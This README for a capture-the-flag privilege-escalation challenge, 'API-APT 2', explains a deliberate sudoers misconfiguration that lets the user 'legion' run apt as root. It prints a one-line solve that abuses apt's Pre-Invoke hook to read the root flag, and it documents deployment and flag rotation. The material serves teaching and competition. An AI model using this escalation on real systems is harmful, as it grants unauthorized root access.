# API-APT 2

The privilege-escalation half of the API-APT box. Once you have a `legion` shell from the [API-APT](../../web/api-apt/README.md) web challenge, a `sudo` misconfiguration takes you to root: `legion` may run `sudo apt`, and `apt` is a GTFOBins binary whose config hooks run as root.

## Challenge Description

- Category: Misc
- Difficulty: Easy
- Author: @cane
- Files: None (shares the API-APT box; no separate handout)

> You have a foothold on the API-APT box as `legion`. Finish the job and become root.

## How It Works

`legion` may run `sudo apt` (`/etc/sudoers.d/legion`: `legion ALL=(ALL) NOPASSWD: /usr/bin/apt`). `apt` is a GTFOBins binary: its `APT::Update::Pre-Invoke` hook runs an arbitrary shell command as root, so no interactive pager escape is even needed.

## Intended Solve

From the `legion` foothold:

```sh
sudo apt -o APT::Update::Pre-Invoke::="cat /root/root.txt" update
```

The hook runs as root and prints the root flag.

Full writeup: [sol/README.md](sol/README.md).

## Layout

- `sol/solve.py`: the root-flag solver (replays the API-APT foothold, then escalates)
- `sol/README.md`: the writeup

The box image and both flags live under `web/api-apt/src/`; this challenge adds no files of its own.

## Deployment

There is no separate deployment — this challenge shares the API-APT box. In the finals that is each team's own API-APT instance, started from CTFd's container plugin on the API-APT challenge. Locally, deploy `web/api-apt` (see its README) and point the solver at the same host and port:

```sh
python3 sol/solve.py 127.0.0.1 22031
```

The solver needs `requests`.

## Flag Configuration

The root flag lives in `web/api-apt/src/flags/root.txt`, is bind-mounted read-only by `web/api-apt/compose.yaml` (or copied into the finals `cybltz/api-apt:finals` image), and is installed to `/root/root.txt` (root-owned, mode 600) at boot by the box's entrypoint. The image built from `src/Dockerfile` never contains it. To rotate, edit `web/api-apt/src/flags/root.txt`, recreate the local container or rebuild the finals image, and update this `challenge.yml` to match.
